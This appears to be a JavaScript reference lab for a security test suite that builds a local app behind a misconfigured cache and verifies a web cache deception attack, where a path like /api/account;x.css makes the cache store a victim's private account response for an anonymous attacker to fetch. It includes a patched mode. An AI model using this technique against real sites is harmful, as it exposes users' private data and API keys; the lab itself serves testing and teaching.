// Reference lab: a cache in front of the app stores any 200 whose URL path ends in a static
// extension, keyed on the raw URL. The app treats ";" as a path-parameter delimiter (as
// Spring/Tomcat do), so /api/account;x.css is /api/account to the app and a .css file to
// the cache. Vulnerable: the cache ignores the origin's Cache-Control: no-store.
// Patched: the cache honours no-store/private.
import { client, forward, json, serve } from './_kit.mjs';

export const meta = { playbook: 'web-cache-deception-delimiter' };
const STATIC = /\.(css|js|png|jpg|gif|svg|ico|woff2?|ttf|map)$/i;

export async function start({ patched }) {
  const sessions = new Map([['victim-session-7f3a', 'robin']]);
  const app = await serve((req, res) => {
    const path = req.url.split('?')[0].split('/').map((s) => s.split(';')[0]).join('/');
    const user = sessions.get(/(?:^|;\s*)sid=([^;]+)/.exec(req.headers.cookie ?? '')?.[1]);
    if (path === '/static/site.css') {
      res.writeHead(200, { 'content-type': 'text/css', 'cache-control': 'public, max-age=600' });
      return res.end('body{margin:0}');
    }
    if (path === '/api/account') {
      if (!user) return json(res, 401, { error: 'login required' });
      return json(res, 200, { user, apiKey: 'sk_live_VICTIM-API-KEY-MARKER' }, { 'cache-control': 'no-store, private' });
    }
    return json(res, 404, { error: 'not found' });
  });
  const cache = new Map();
  const edge = await serve(async (req, res, _url, raw) => {
    const key = req.url;
    const path = req.url.split('?')[0];
    const hit = req.method === 'GET' && cache.get(key);
    if (hit) {
      res.writeHead(hit.status, { ...hit.headers, 'x-cache': 'HIT', age: String(Math.floor((Date.now() - hit.at) / 1000)) });
      return res.end(hit.body);
    }
    const up = await forward(app.url, { method: req.method, path: req.url, headers: req.headers, body: raw });
    const noStore = /no-store|private/i.test(up.headers['cache-control'] ?? '');
    const cacheable = req.method === 'GET' && up.status === 200 && (STATIC.test(path) || path.startsWith('/static/')) && !(patched && noStore);
    if (cacheable) cache.set(key, { ...up, at: Date.now() });
    res.writeHead(up.status, { ...up.headers, 'x-cache': 'MISS' });
    res.end(up.body);
  });
  return { url: edge.url, close: async () => (await edge.close(), await app.close()) };
}

export async function verify(base) {
  const http = client(base);
  const victim = { cookie: 'sid=victim-session-7f3a' };
  const s1 = await http('GET', '/static/site.css');
  const s2 = await http('GET', '/static/site.css');
  const anon = await http('GET', '/api/account');
  const suffix = await http('GET', '/api/account/x.css', { headers: victim }); // path confusion: the app 404s
  const delim = await http('GET', '/api/account;probe', { headers: victim }); // origin delimiter: same as /api/account
  const url = `/api/account;wcd-${Date.now()}.css`;
  const primed = await http('GET', url, { headers: victim });
  const stolen = await http('GET', url);
  return {
    control: anon.status === 401,
    controlEvidence: `unauthenticated /api/account ${anon.status}; static ${s1.headers.get('x-cache')}→${s2.headers.get('x-cache')}`,
    ok: stolen.headers.get('x-cache') === 'HIT' && stolen.text.includes('VICTIM-API-KEY-MARKER'),
    evidence: `/api/account/x.css ${suffix.status}, ;probe ${delim.status}; victim primes ${primed.headers.get('x-cache')}, attacker gets ${stolen.status} ${stolen.headers.get('x-cache')}`,
    steps: ['confirm-cache', 'map-cache-rules', 'find-sensitive-response', 'delimiter-discovery', 'prime-and-fetch'],
  };
}
